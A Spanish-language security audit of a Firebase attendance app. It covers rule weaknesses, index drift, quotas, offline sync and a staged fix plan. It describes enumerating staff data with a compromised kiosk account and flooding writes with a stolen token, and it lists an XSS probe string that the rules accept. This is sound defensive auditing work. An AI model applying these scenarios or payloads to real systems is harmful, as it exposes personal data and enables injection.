# AUDITORÍA INTEGRAL — Sistema de Control de Asistencia HEPA

**Fecha:** 10 de noviembre de 2026
**Alcance:** código de la aplicación (`js/`), reglas de Firestore y Storage,
`firebase.json`, consultas e índices, PWA, exportaciones, documentación,
respaldo/restauración y operación.
**Modo:** solo diagnóstico. **No se modificó** código de la aplicación ni
`firestore.rules` (congelado). Lo único nuevo son pruebas que demuestran los
problemas y este informe. Nada se ejecutó contra producción: el emulador local
(`demo-hepa`) es el único destino de las pruebas.

> **Estado esperado de la suite normal.** Antes de empezar, `npm test`
> ya tenía **1 prueba fallando** (`tests/entornos.test.js:110`, ver [A-009]) por
> el estado **no confirmado** de `firestore.indexes.json`. **Resuelto en el
> Bloque 1**: índices canónicos, `EXPECTED_INDEXES = 0`, manifiesto regenerado y
> `npm test` **108/108**. La causa de la reescritura (`firebase init firestore`)
> está demostrada en `docs/AUDITORIA-CORRECCIONES.md` §Bloque 1.1.

---

## 1. Resumen por severidad

| Severidad | Nº | IDs |
|---|--:|---|
| **P0** (bloquea salida en vivo) | 2 | A-002 (→ P1 por tu decisión y **corregido**), A-003 (**corregido**) |
| **P1** (alto) | 13 | A-001, **A-011 (sube a P1)**, A-004, A-005, A-006, A-007, A-012, A-013, A-014, A-015, A-016, A-017, A-018 |
| **P2** (medio) | 14 | A-008, A-009, A-020, A-021, A-022, A-023, A-024, A-025, A-026, A-027, A-028, A-030, A-031, A-040 |
| **P3** (mejora) | 10 | A-019, A-041, A-042, A-043, A-044, A-045, A-046, A-047, A-050, A-051 |

> **Total: 39 hallazgos con ID asignado.** Los identificadores A-010 y
> A-029 quedaron sin uso (reservados al redactar el informe).

**Cómo leer «ESTADO»:** *VERIFICADO* = comprobado en el código (con
`archivo:línea`) o reproducido con una prueba de `tests/auditoria/`.
*SUPUESTO* = no demostrado en este equipo (normalmente requiere la consola de
Firebase o un dispositivo real). *corregido* / *pendiente* = avance del plan de
la sección 2 (detalle en `docs/AUDITORIA-CORRECCIONES.md`).

---

## 2. Plan de corrección priorizado (revisado con tus correcciones)

Un commit por bloque; las pruebas (`npm test`, `npm run test:rules`,
`npm run test:scripts`) en verde al final de cada uno.

| Bloque | Qué | Hallazgos | Estado |
|---|---|---|---|
| 1 | **Higiene**: índices canónicos (`{ "indexes": [], "fieldOverrides": [] }`), `EXPECTED_INDEXES`, manifiesto, documento de índices, prueba flamante, docs (SEGURIDAD, README, DESPLIEGUE), `dist/` regenerado | A-002, A-003, A-014, A-018, A-031, A-045b, A-009 | **corregido** |
| 2 | **Uso diario** (sin tocar reglas): cierre de sesión del admin, inactividad 10 min, código bloqueado al editar, reintento de rechazados, aviso de reloj, una sola pestaña, borrado en lotes, aviso global de errores, `resource-exhausted`, recarga con formulario, desvincular borra todo, permisos por pestaña | A-004, A-005, A-006, A-007, A-008, A-012, A-015, A-016, A-017, A-024, A-027, A-028, A-042, A-043 | **corregido** (A-006 y A-042, parcial) |
| 3 | **Exportaciones y dependencias**: `sanitizeCell`, CSV UTF-8 con BOM en lugar de Excel, jsPDF/autotable al día, versiones exactas, `npm audit` antes/después | A-040, A-013 | pendiente |
| 4 | **Reportes por rango de fechas**: propuesta escrita (consulta, índices, aviso de límite) **antes** de implementar | A-025 | **pendiente de tu OK** |
| 5 | **Reglas** (diff preparado, sin aplicar hasta tu aprobación): kiosco sin `get` de `employees`, alfabeto de nombre y cargo, `createdAt`, `dayKey`, índice | A-001, A-020, A-021, A-022, A-023 | **pendiente de tu OK** |
| 6 | **Controles operativos y calidad**: `incident-cleanup`, `revoke-user`, INCIDENTES, anomalías, diagnóstico, respaldo semanal, ESLint, Playwright, volumen y resistencia | A-011, A-044, A-045, A-046, A-047, A-050, A-051 | pendiente |

> **A-011 ya no se implementa con documento «slot» ni Cloud Functions** (P1):
> transacciones no disponibles sin conexión, `exists()` no ve lo escrito en el
> mismo lote (haría falta `existsAfter()`), un slot por persona/acción/día
> bloquea usos legítimos y cualquier límite de frecuencia choca con la ráfaga
> de la cola offline al reconectar. Se cubre con **controles operativos** en el
> Bloque 6.
>
> **A-023 sin `people.all(...)`**: las reglas de Firestore no tienen bucles ni
> lambdas; solo se limita el tamaño de la lista y las claves del documento.

El detalle de lo hecho está en [`docs/AUDITORIA-CORRECCIONES.md`](AUDITORIA-CORRECCIONES.md).


---

## 3. Hallazgos por área

### Área 1 — Reglas de seguridad (`firestore.rules`, `storage.rules`, `firebase.json`)

**Pruebas:** `tests/auditoria/areas1-reglas.test.js` (49 pruebas, todas en
verde) y `tests/auditoria/lib/cobertura.mjs` (informe
`docs/auditoria-cobertura.md`).

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-001 | P1 | Con una cuenta de kiosco comprometida, el personal completo es enumerable (`get` por código + índice del kiosco con todos los códigos). | VERIFICADO |
| A-002 | P1 | `firestore.indexes.json` tenía 4 índices sin confirmar (el commit tenía 7) porque `firebase init firestore` lo reescribió; `firebase.json` lo publicaría. **Corregido**: `{ "indexes": [], "fieldOverrides": [] }`, `EXPECTED_INDEXES = 0`, manifiesto y DESPLIEGUE §1.3 alineados. El «3 índices en producción» es SUPUESTO. | **corregido** (Bloque 1) |
| A-003 | P0 | La tabla de permisos y la sección de riesgos de `docs/SEGURIDAD.md` no coinciden con las reglas ni con la conducta real. **Corregido**: tabla por unidad de permiso (`get`/`list`/`read`), riesgos con «detectable con» y justificación correcta de la anulación. | **corregido** (Bloque 1) |
| A-011 | P1 | Nada limita la cantidad de asistencias que escribe el kiosco. **Decisión: NO** documento «slot» ni Cloud Functions (las transacciones no funcionan sin conexión, `exists()` no ve lo del mismo lote, un slot por persona/acción/día bloquea usos legítimos y un límite de frecuencia choca con la ráfaga al reconectar). Se resuelve con **controles operativos** en el Bloque 6. | **pendiente** (Bloque 6) |
| A-012 | P1 | Un `permission-denied` se marca «rechazado» y no se puede reintentar desde la interfaz. **Corregido**: botón «Reintentar» (solo rechazos de cuota/conexión, tras `logExistsOnServer()`), motivo legible y `logId` en el CSV. | **corregido** (Bloque 2) |
| A-016 | P1 | Reloj adelantado/atrasado: el servidor rechaza y la app no avisa. **Corregido**: comparación con la cabecera `Date` de la propia app (HEAD sin caché), aviso y bloqueo si el desfase supera 2 min; sin red, último desfase guardado. | **corregido** (Bloque 2) |
| A-020 | P2 | Sin validación de contenido: nombre de solo saltos de línea, cargo con `<script>`, `personName` con espacios. | VERIFICADO (prueba) |
| A-021 | P2 | `employees.createdAt` es libre (fecha del cliente, incluso futura). | VERIFICADO (prueba) |
| A-022 | P2 | `dayKey` no se compara con `clientTs`. | VERIFICADO (prueba) |
| A-023 | P2 | `settings/kiosk_index` acepta entradas con campos extra. | VERIFICADO (prueba) |

#### A-001 · Enumeración del personal con la cuenta de kiosco (P1) — VERIFICADO

**Dónde:** `firestore.rules:115` (`allow get: if isStaff() || isKiosk()`),
`firestore.rules:255` (índice del kiosco), `js/config.js:102`
(`pattern: /^[A-Z0-9][A-Z0-9-]{1,19}$/`), `js/repository.js:103`
(`getPersonByCode`), `js/offline/kioskIndex.js` (índice con `code`, nombre
corto y `active` de TODOS).

**Escenario paso a paso**
1. Alguien obtiene la sesión de una tablet (dispositivo sin bloqueo, token
   extraído o contraseña del kiosco que no se rotó al retirar el equipo).
2. Lee `settings/kiosk_index` con un `get`: lista completa de códigos, nombres
   cortos y estado.
3. Para cada código hace `get` de `employees/{code}`: nombre completo, cargo y
   `photoUrl`.
4. Si el índice está desfasado, prueba códigos: el patrón es corto y
   predecible (`HEPA-001`, `HEPA-002`…).

**Impacto:** fuga de datos personales y base para fichar por otros. `list` está
denegado, así que no hay volcado de una vez, pero sí enumeración dirigida.

**Prueba:** `areas1-reglas.test.js` → *A-001 · demuestra fallo conocido: el
kiosco lee la ficha COMPLETA por código*.

**Opciones evaluadas**

| Opción | Ventaja | Costo | Migración |
|---|---|---|---|
| **Códigos largos e impredecibles** (10 caracteres base32) | Corta la fuerza bruta | Cambiar `CODE_RULES`, `isValidCode` y la impresión de credenciales | QRs y códigos nuevos |
| **Directorio mínimo** `kiosk_directory/{code} = {name, active}` y el kiosco lee SOLO esa colección | El kiosco deja de ver cargo, foto e historial | Reglas nuevas + dos escrituras por cambio + cambiar `getPersonByCode` | Convivencia de semanas y script de relleno |
| **App Check en modo Aplicar** | Bloquea clientes no oficiales con token robado | reCAPTCHA v3 + 1–2 semanas en monitor | Bajo |
| **Combinar** directorio + App Check | El kiosco ve lo mínimo y solo desde la app | 3–5 d | Media |

**Recomendación:** App Check en Aplicar (ya preparado,
`js/firebase.js:65-83`) + directorio mínimo. Códigos largos solo si el personal
acepta credenciales nuevas.


#### A-002 · Índices sin confirmar y consultas reales (P0) — VERIFICADO

**Dónde:** `firestore.indexes.json` (4 índices, sin salto de línea final),
`firebase.json:37-40`, `integrity.manifest.json`,
`scripts/integrity-check.mjs:30` (`EXPECTED_INDEXES = 7`),
`docs/DESPLIEGUE.md` §1.3 (dice «siete»).

**Estado actual**
- El archivo de trabajo tenía **4 índices**, todos de `attendance_logs`
  (`dayKey+clientTs`, `personId+clientTs`, `origin+clientTs`,
  `deviceId+clientTs`).
- El commit `d4e6ebb` (Fase 5.1) lo creó con **7** (añadía `permisos.fecha`,
  `incapacidades.inicio` y `audit_log.ts`); el commit `5ce3166` **no lo tocó**,
  solo añadió el manifiesto y el guard. El archivo **no estaba confirmado**
  (`git status` → `M firestore.indexes.json`).
- `npm run integrity:check` fallaba: «tiene 4 índices; se esperan al menos 7» +
  «cambió respecto al hash aprobado».
- **Por qué se reescribió**: `firebase init firestore` (Fase 6) descarga los
  índices existentes y sobrescribe el archivo **antes** de preguntar (demostrado
  con `git log`/`reflog`, el historial de la shell y el código de
  `firebase-tools`: ver `docs/AUDITORIA-CORRECCIONES.md` §Bloque 1.1).
- `firebase.json` publica ese archivo tal cual, así que un `deploy:firestore`
  borraría del proyecto los índices que no estén en el archivo.

**Consultas reales de la app** (todas las `getDocs`/`onSnapshot`/`query`):

| # | Consulta | Archivo:línea | Filtro / orden | Índice necesario |
|---|---|---|---|---|
| 1 | `query(employees, orderBy('name'), limit(1000))` | `js/repository.js:89` | orden por `name` | Ninguno (campo único automático) |
| 2 | `onSnapshot(attendance_logs, orderBy('clientTs','desc'), limit(1000))` | `js/repository.js:275` | orden por `clientTs` | Ninguno |
| 3 | `collection(attendance_corrections)` sin orden | `js/repository.js:382` | — | Ninguno |
| 4 | `getDocs(permisos)` y `getDocs(incapacidades)` por persona | `js/repository.js:200-201` y `:214-225` | orden en cliente | Ninguno |
| 5 | `getDoc(employees/{code})` (kiosco) | `js/repository.js:107` | — | Ninguno |
| 6 | `getDocFromServer(attendance_logs/{id})` | `js/repository.js:326` | — | Ninguno |
| 7 | `getDoc(settings/kiosk_index)` | `js/repository.js:396` | — | Ninguno |

**Conclusión:** **ninguna consulta de la aplicación exige índice compuesto
hoy**. Los 4 índices de `attendance_logs` eran previsión; los 3 históricos
tampoco los usa ninguna consulta. El panel filtra en memoria (A-025).

> **SUPUESTO (no verificado):** la auditoría dio por hecho que «hoy existen 3
> índices en producción». **Nunca se ha desplegado ni consultado la consola del
> proyecto real**: ese dato no está demostrado y no se usa para decidir nada.

**Riesgo real:** el P0 no era «falta un índice para una consulta» sino que el
archivo publicado **borra índices sin decisión explícita** y que la comparación
automática («se esperan 7») ya no representa la realidad.

**Solución aplicada (Bloque 1)**
1. Conjunto definitivo: `{ "indexes": [], "fieldOverrides": [] }` (el panel
   filtra en memoria; ninguna consulta lo exige).
2. `EXPECTED_INDEXES = 0` en `scripts/integrity-check.mjs` (+ forma canónica) y
   `npm run integrity:update` regeneró `integrity.manifest.json`.
3. `docs/DESPLIEGUE.md` §1.3 reescrita con la tabla de consultas y la forma
   canónica. Si el Bloque 4 (reportes por rango) necesita índices, se añadirán
   allí **con** su `EXPECTED_INDEXES`.

#### A-003 · La tabla de permisos y los riesgos no coinciden con las reglas (P0 documentación) — **corregido** (Bloque 1)

**Dónde:** `docs/SEGURIDAD.md:44-67` (tabla) y `:177-193` (riesgos
residuales), frente a `firestore.rules` y al cliente.

| Filas / afirmación | La documentación dice | Lo real |
|---|---|---|
| `attendance_corrections` — update/delete | ❌ | `firestore.rules:220` `if false`. **Correcto.** Pero la justificación (§2 decisión 2: «un segundo intento falla porque `setDoc` sobre un id ocupado requiere `update`») es inexacta: `setDoc` es un *upsert*; falla porque no se permite `update`. |
| `employees/*/permisos` — read supervisor ✅ / `incapacidades` ❌ | correcto | `firestore.rules:131` / `:145`. **La app viola el modelo**: `js/main.js:134-153` suscribe permisos de todas las personas para supervisor y `js/main.js:209-213` solo oculta la pestaña (las suscripciones siguen vivas, A-024). |
| `audit_log` — read solo admin | correcto | `firestore.rules:226`. Sin hallazgo en reglas. |
| §6 riesgo «fichar por otra persona» — *mitigación*: «anti-duplicado de 60 s, bloqueo tras 5 intentos» | sugiere límite del servidor | Esos controles viven SOLO en el cliente (`js/offline/counters.js`, `js/asistencia.js`); las reglas no aplican ninguno (A-011). |
| §3 «si el reloj … la app debe informarlo con un mensaje claro» | requisito | No existe esa comprobación (A-016). |

**Solución aplicada (documentación, Bloque 1):** §2 reescrita como «la regla» con
la unidad de permiso real de cada rama (`get`, `list` o `read`) y aclaración de
que el `get` del kiosco es **irrestricto** (A-001); §6 pasa de «mitigado por» a
**«detectable con»** + «limita el daño», y se añade el riesgo de enumeración. La
justificación de la anulación se corrigió: la app usa
`setDoc(doc(db,'attendance_corrections',logId), …)`; la regla solo permite
`create` y niega `update`, así que un segundo `setDoc` sobre el mismo id se
evalúa como actualización de un documento existente y **se deniega**.

#### A-011 · Sin límite de escritura para el kiosco (P1, reubicado) — **pendiente** (Bloque 6)

**Dónde:** `firestore.rules:164-197` (solo valida tipos y formatos).
**Prueba:** *A-011 · demuestra fallo conocido: 10 registros idénticos seguidos
son aceptados*.

**Escenario:** cuenta de kiosco comprometida (o un script con el token) crea
10 000 documentos válidos de `attendance_logs` en un minuto, con `clientTs` de
hoy y `personId` de personas reales. Cada escritura cuesta en Blaze y ensucia
los reportes; el anti-duplicado de la app no interviene porque no se usa la app.

**Impacto:** coste económico, datos falsos y ningún aviso automático (A-050).

**Decisión (11-11-2026): NO se implementa el documento «slot» ni Cloud
Functions.** Motivos:

1. **Las transacciones no funcionan sin conexión.** El kiosco debe poder
   registrar con la tablet sin red; una transacción que escribe el slot y el
   log falla offline y rompería el uso diario.
2. **`exists()` no ve lo creado en el mismo lote.** Aunque se hiciera con un
   lote, la comprobación del slot tendría que ser `existsAfter()`, que complica
   la regla sin resolver el problema real.
3. **Un slot por persona/acción/día bloquea usos legítimos** (volver a entrar
   tras una salida, dos turnos, correcciones del mismo día).
4. **Cualquier límite de frecuencia en reglas choca con la ráfaga de la cola
   offline al reconectar**: todos los pendientes se envían de golpe y el
   servidor los rechazaría en bloque.

**Solución (Bloque 6): controles operativos.** `scripts/incident-cleanup.mjs`
(filtra por `deviceId` y ventana de tiempo, con dry-run),
`scripts/revoke-user.mjs` (revoca tokens), `docs/INCIDENTES.md` (cuenta de
kiosco comprometida, tablet perdida) y una **vista de anomalías** en el panel
(ráfagas por persona o dispositivo, checks fuera de horario, dispositivos con
pendientes de más de 24 h). Sin colecciones nuevas y sin cambiar reglas.

**Solución propuesta (no aplicada).** Las reglas no pueden contar documentos:

*(a) Documento «slot» por persona, acción y día (id determinista)* — **DESCARTADO**

```diff
+    match /attendance_slots/{slotId} {
+      allow read: if isStaff();
+      allow create: if (isKiosk() || isAdmin())
+        && slotId.matches('^[A-Z0-9-]{2,20}_(ENTRADA|COMIDA_SALIDA|COMIDA_REGRESO|SALIDA)_[0-9]{4}-[0-9]{2}-[0-9]{2}$')
+        && request.resource.data.keys().hasOnly(['personId', 'action', 'dayKey', 'logId'])
+        && request.resource.data.personId + '_' + request.resource.data.action + '_' + request.resource.data.dayKey == slotId;
+      allow update, delete: if false;
+    }
@@
     match /attendance_logs/{logId} {
       allow create: if (isKiosk() || isAdmin())
+        && exists(/databases/$(database)/documents/attendance_slots/$(request.resource.data.personId + '_' + request.resource.data.action + '_' + request.resource.data.dayKey))
```

`js/repository.js` `createLog()` escribiría el slot y el log en **una
transacción** (si el slot ya existe, la entrada duplicada del día se rechaza en
el servidor).

*Pruebas a añadir:* «la segunda ENTRADA del día de la misma persona es
rechazada», «dos personas a la misma hora se aceptan», «el kiosco no puede
borrar el slot», «sin red el slot también queda en la caché (sigue siendo
idempotente)».

*(b) Cloud Functions + App Check en Aplicar:* una Function `onDocumentCreated`
valida la ráfaga por `deviceId`. Requiere plan Blaze y Functions (hoy no hay).

**Esfuerzo:** (a) 2–3 d con migración del día en curso; (b) 5 d.

> Las dos propuestas anteriores (§(a) y §(b)) se conservan solo como registro
> histórico: **no se implementan** (decisiones 1–4 de arriba). Se sustituyen por
> los controles operativos del Bloque 6.


#### A-012 · Rechazo marcado sin verificación y sin reintento (P1) — VERIFICADO

**Dónde:** `js/asistencia.js:267-269` (`markRejected` en el `catch` de la
promesa de `setDoc`), `js/offline/sync.js:59-84` (si el documento **no existe**
en el servidor lo marca `not-confirmed` y **no** lo reenvía),
`js/repository.js:338-353` (`retryLog` existe pero **ninguna vista lo llama**).

**Escenario:** la tablet escribe sin red; el token del kiosco se revoca antes de
sincronizar. Al volver la red Firestore reintenta, el servidor responde
`permission-denied`, la app marca **rechazado** y no hay botón para reenviar.

**Impacto:** pérdida operativa silenciosa: el cheque existe en la tablet (como
«rechazado») y no en la base; el administrador debe recuperarlo del CSV y
capturarlo a mano.

**Solución propuesta:** botón «Reintentar» en `renderQueue()`
(`js/views/admin.js:152-192`) que llame a `retryLog()` tras
`logExistsOnServer()`; incluir `logId` en `rejectedToCsv()`. **Esfuerzo:** 1 d.

#### A-016 · Reloj del dispositivo sin aviso (P1) — VERIFICADO (código)

**Dónde:** `firestore.rules:188-189` (de −30 días a +5 min),
`js/asistencia.js:206-277` (no compara relojes), `docs/SEGURIDAD.md:115-117`
(lo exige).

**Escenario:** tablet con la fecha en 2019 o adelantada 2 h. Cada check se
confirma («Registrado») porque entra en la caché; minutos después el servidor lo
rechaza y aparece como rechazado sin explicar el motivo. Con más de 30 días de
desfase **todos** se rechazan.

**Pruebas del límite:** `areas1-reglas.test.js` → *rechaza clientTs en el futuro
lejano* y *clientTs de hace más de 30 días*.

**Solución propuesta:** comparar `clientTs` con la hora del servidor (por
ejemplo `settings/server_time` de solo lectura) y bloquear el registro con un
aviso «Revisa la fecha y hora de la tablet». **Esfuerzo:** 1 d.

#### A-020 a A-023 · Validación de contenido en reglas (P2) — VERIFICADO (pruebas)

| ID | Regla | Hoy acepta | Prueba |
|---|---|---|---|
| A-020 | `employees.name` (`:122-123`), `role` (`:124`), `attendance_logs.personName` (`:179-180`) | `"\n\n"`, `"  "`, `<script>alert(1)</script>` | *acepta un name de solo saltos de línea*, *personName de solo espacios*, *acepta un rol con caracteres de control* |
| A-021 | `employees.createdAt` (`:119`) | cualquier fecha, incluso 2099 | *acepta un createdAt manipulable por el cliente* |
| A-022 | `attendance_logs.dayKey` (`:190`) | `2020-01-01` con `clientTs` de hoy | *dayKey NO se compara con clientTs* |
| A-023 | `settings/kiosk_index.people` (`:260-261`) | `{code,name,active,sueldo:1000}` | *el índice acepta entradas con campos extra* |

**Solución propuesta (diff, sin aplicar).** Ojo: el patrón de nombres exige
decidir el alfabeto (acentos, apóstrofe, guion).

> **Correcciones aceptadas (11-11-2026) — el diff de abajo queda sustituido por
> esto en el Bloque 5:**
>
> - **A-020:** el patrón propuesto deja pasar nombres de **solo espacios** (el
>   espacio está dentro de la clase). El **primer carácter debe ser una letra**.
>   Alfabeto aprobado: letras (incluidas acentuadas y ñ/ü), números, espacio,
>   punto, coma, apóstrofe y guion; en `role` también `/`, `&` y paréntesis.
>   Nombre 2–80 y cargo hasta 60; `personName` igual. Sin saltos de línea ni `<`
>   ni `>`. **En Firestore no se puede escribir la clase literal con acentos**
>   (comprobado en este equipo): el motor RE2 ignora `\u00C0-\u017F` y
>   `[A-Za-zÁÉ…]` no coincide con «Ñandú»; hay que usar `\p{L}`.
> - **A-020:** el escape de la comilla simple (`\'`) **se probará en el
>   emulador**; no se dará por bueno sin prueba.
> - **A-023:** `people.all(...)` **no existe** en las reglas de Firestore (no hay
>   bucles ni lambdas). Solo se limita el **tamaño de la lista** y las **claves
>   del documento** (`settings/kiosk_index`), no la forma de cada elemento.

```diff
@@ employees (create, update)
-        && isText(request.resource.data.name, 80)
-        && request.resource.data.name.size() >= 2
+        && request.resource.data.name is string
+        && request.resource.data.name.size() >= 2
+        && request.resource.data.name.size() <= 80
+        && request.resource.data.name.matches('^[A-Za-zÁÉÍÓÚÜÑáéíóúüñ0-9 .,\\'-]+$')
@@ employees
-        && isText(request.resource.data.role, 60)
+        && request.resource.data.role is string
+        && request.resource.data.role.matches('^[A-Za-zÁÉÍÓÚÜÑáéíóúüñ0-9 .,\\'/-]{0,60}$')
+        && (!('createdAt' in request.resource.data) || request.resource.data.createdAt == request.time)
@@ settings/kiosk_index
+        && request.resource.data.people.all(p,
+             p.keys().hasOnly(['code', 'name', 'active']) && p.keys().hasAll(['code', 'name', 'active']))
```

Para A-022 no hay conversión de zona horaria en reglas: la alternativa es
**no confiar en `dayKey`** y calcularlo en el reporte desde `clientTs` (cambio
de app).

#### Resto del área 1 — qué se comprobó y resultado

- **`storage.rules`:** todo denegado (`storage.rules:11-15`); la app no usa
  Storage (sin `getStorage`/`storage()` en `js/`). **Sin hallazgos.**
- **Cabeceras de `firebase.json`:** CSP, HSTS, nosniff, Referrer-Policy,
  Permissions-Policy (`camera=(self)`), X-Frame-Options, COOP y CORP presentes
  (`firebase.json:6-22`); `Cache-Control` correcto. **Sin hallazgos** (la CSP
  frente a dependencias externas se trata en A-014).
- **`rewrites`:** `** → /index.html` (SPA sin rutas). **Sin hallazgos.**
- **`ignore` y `dist/`:** 30 archivos, 2.6 MB, sin `.env`, respaldos, capturas
  ni pruebas. **Sin hallazgos.**
- **Tipos erróneos, ids raros, números negativos, listas enormes, roles en
  mayúsculas, claims ausentes:** cubiertos por pruebas; **rechazados** salvo lo
  listado arriba.
- **Proveedor anónimo:** las reglas no miran `sign_in_provider`; un usuario
  anónimo **con claim `role`** sería tratado como ese rol. Hoy los claims solo
  se ponen con el Admin SDK (`scripts/set-claims.mjs`): riesgo **teórico**. Se
  cierra desactivando el proveedor anónimo (A-019, P3).
- **Ramas de reglas sin cobertura:** las 4 denegaciones explícitas; cerradas
  con `A-012 · ramas de denegación explícita`. Detalle en
  `docs/auditoria-cobertura.md`.


---

### Área 2 — Consultas, índices y cuotas

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-002 | P0 | (índices) Ver área 1. | **corregido** |
| A-024 | P2 | Suscripciones de permisos: el supervisor abre una por persona y la pestaña se oculta sin cancelarlas. **Corregido**: solo se suscriben al abrir «Registros» y se cancelan al salir. | **corregido** (Bloque 2) |
| A-025 | P2 | Los listeners no tienen filtro de fecha ni paginación: 1000 registros por regla de Firestore. | VERIFICADO |
| A-026 | P2 | Cada escritura del kiosco cuesta 1 lectura extra por `exists()`; cada cambio de persona cuesta 1 lectura del índice + escritura de hasta 5000 entradas. | VERIFICADO (código) |
| A-027 | P2 | Con datos reales se agota la cuota gratuita; la app no distingue `resource-exhausted` en los mensajes. **Corregido parcial**: al registrar se espera un instante la confirmación y, si es `resource-exhausted`, se dice «guardado en este dispositivo, pendiente de enviar» (las cifras de cuota siguen siendo SUPUESTO). | **corregido** (Bloque 2) |

#### A-024 · Suscripciones de permisos sin cancelar para supervisor (P2) — VERIFICADO

**Dónde:** `js/main.js:134-153` (`refreshPermitsSubscriptions`: una suscripción
a `permisos` **por persona**), `:209-213` (`applyRoleToUi` solo oculta
`#tab-records`), `:171` (`renderLogs`).

**Escenario:** supervisor abre el panel con 100 personas → 100 listeners
`onSnapshot` abiertos aunque su pestaña de registros esté oculta. Cada cambio en
cualquier permiso re-renderiza toda la lista de asistencias.

**Impacto:** lecturas innecesarias (cada listener descarga la subcolección al
abrir) y memoria. **Solución:** suscribir permisos solo al abrir la pestaña
«Registros» y solo con rol admin; cancelar al cerrarla. **Esfuerzo:** 0,5 d.

#### A-025 · Listeners sin rango de fechas ni paginación (P2) — VERIFICADO

**Dónde:** `js/repository.js:89` (`limit(1000)` personas) y `:275`
(`limit(1000)` registros por `clientTs`).

**Escenario:** con 100 personas × 4 cheques × 250 días = 100 000 registros, el
panel solo ve los 1000 más recientes y los filtros de fecha se aplican **en
memoria** (`js/views/admin.js:84-94`) sobre esos 1000: un reporte de enero deja
de ser correcto en cuanto se superan los 1000 registros desde entonces.

**Impacto:** reportes incompletos sin aviso. **Solución:** filtrar en la
consulta por `dayKey`/`clientTs` (y entonces sí harán falta índices, A-002) o
paginar con `startAfter`. **Esfuerzo:** 2 d.

#### A-026 · Coste de reglas y del índice (P2) — VERIFICADO (código)

Medido por lectura del código, no en producción:

| Operación | Lecturas extra | Escrituras | Nota |
|---|---|---|---|
| Alta de persona (`createPerson`) | 1 (`readKioskIndex`) | 2 (`employees` + índice completo) | El índice reescribe **todas** las entradas |
| Edición / activar-desactivar (`updatePerson`) | 1 | 2 | Ídem |
| Baja (`deletePerson`) | 1 + 2 (`getDocs` de permisos e incapacidades) | 1 + N + 1 (índice) | Un solo lote |
| Check del kiosco (`createLog`) | **1 por `exists()`** (`firestore.rules:178`) | 1 | Lectura local si la caché está caliente |
| Corrección (`cancelLog`) | 1 (`exists()` en la regla) | 1 | |

Con A-011 (a) se añadiría **1 lectura más por check**. **Solución:** mantener el
índice por documento (`kiosk_directory/{code}`) en lugar de reescribir la lista
de 5000. **Esfuerzo:** incluido en A-001.

#### A-027 · Cuotas (P2) — SUPUESTO (cifras) / VERIFICADO (mensajes)

**Estimación** (4 checks por persona y día, 22 días laborables, panel abierto 20
veces al día). Se **supone** una cuota Spark de 50 000 lecturas y 20 000
escrituras diarias: hay que confirmarla en la consola (no se comprobó en
producción).

| N personas | Escrituras/día (checks) | Lecturas por check | Lecturas del panel/día (20 × 1000) | Total lecturas/día | ¿Cabe en Spark? |
|--:|--:|--:|--:|--:|---|
| 20 | 80 | 80 | 20 000 | ≈ 20 100 | Sí (≈40 %) |
| 50 | 200 | 200 | 20 000 | ≈ 20 500 | Sí (≈41 %) |
| 100 | 400 | 400 | 20 000 | ≈ 20 900 | Sí (≈42 %) |

Con más actividad (panel más veces, permisos por persona, primer arranque del
kiosco) se llega al límite. En **Blaze** el coste es de céntimos al día para este
volumen, pero desaparece el techo. Almacenamiento: ~0,5 KB por registro → 100
personas × 4 × 250 días ≈ 50 MB/año.

**Qué pasa al agotar la cuota:** `resource-exhausted`. La app confirma al
usuario **antes** de conocer el resultado; el error se anota como `errorCode`
en el registro local y se ve en el panel, pero el mensaje del kiosco fue
«Registrado». **No se pierde el registro** (caché + CSV de rechazados), pero el
personal cree que fichó. **Solución:** tratar `resource-exhausted` con un aviso
explícito. **Esfuerzo:** 0,5 d.
---

### Área 3 — Registro de asistencia, cola offline y sincronización

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-005 | P1 | Dos pestañas en la tablet: no se detecta; comparten `localStorage` e IndexedDB. **Corregido**: Web Locks (`ifAvailable`) — la segunda pestaña muestra un aviso claro y no permite registrar. | **corregido** (Bloque 2) |
| A-006 | P1 | Dos administradores editando personas: el índice (`settings/kiosk_index`) se pierde («última escritura gana») y no hay «Reconstruir índice». **Corregido**: el índice se escribe en una transacción que RELEE antes de escribir. El botón «Reconstruir índice» queda para el Bloque 6 (el módulo `js/admin/kioskIndexAdmin.js` ya lo implementa en lotes de 400). | **corregido** parcial (Bloque 2) |
| A-007 | P1 | Cambiar el código de una persona crea un duplicado lógico y no migra subcolecciones. **Corregido (opción a)**: el código queda bloqueado al editar y la interfaz explica que se crea otra persona y se desactiva la anterior. | **corregido** (Bloque 2) |
| A-012 | P1 | Rechazos sin verificación y sin reintento (área 1). **Corregido** en el área 1. | **corregido** (Bloque 2) |
| A-015 | P2 | Sin manejador global de errores (`unhandledrejection`/`error`). **Corregido**: manejador global con mensaje genérico en español, sin datos personales. | **corregido** (Bloque 2) |
| A-016 | P1 | Reloj sin aviso (área 1). **Corregido** en el área 1. | **corregido** (Bloque 2) |
| A-017 | P2 | El temporizador de inactividad se reinicia con cualquier toque; en segundo plano se congela. **Corregido**: el contador del kiosco se reinicia solo con interacción en el teclado, `resetKiosco()` al pasar a segundo plano y el ciclo de sincronización se pausa y se reanuda. | **corregido** (Bloque 2) |
| A-028 | P2 | Borrar una persona no garantiza el borrado completo (subcolecciones >500, documentos «fantasma» de la app antigua). **Corregido** para las subcolecciones actuales: borrado en lotes de 400. Los documentos «fantasma» de la app antigua siguen siendo SUPUESTO (no se reprodujo). | **corregido** (Bloque 2) |

Pruebas: `tests/auditoria/areas1-reglas.test.js` (A-011, límites del reloj),
`tests/auditoria/areas7-intermitencia.test.js` y las suites existentes
`tests/offline.test.js` y `tests/asistencia.test.js`, que se ejecutan dentro de
`npm run audit:rules` (60 pruebas en verde).

#### A-005 · Dos pestañas en el kiosco (P1) — VERIFICADO (código)

**Dónde:** `js/firebase.js:120-130` (`persistentMultipleTabManager`),
`js/offline/counters.js` (anti-duplicado en `localStorage`), `js/views/kiosco.js`
(estado de la vista en memoria).

**Escenario:** la tablet abre la app dos veces. Las pestañas comparten IndexedDB
y `localStorage`, así que el anti-duplicado de 60 s **viaja entre ellas**, pero
cada una mantiene su propia persona/código en pantalla y ambas piden la cámara
(la segunda recibe `NotReadableError`). Un check en la pestaña A deja a la B con
el contador de intentos fallidos actualizado sin que el usuario lo sepa.

**Impacto:** confusión y dos registros casi simultáneos desde dos pestañas.
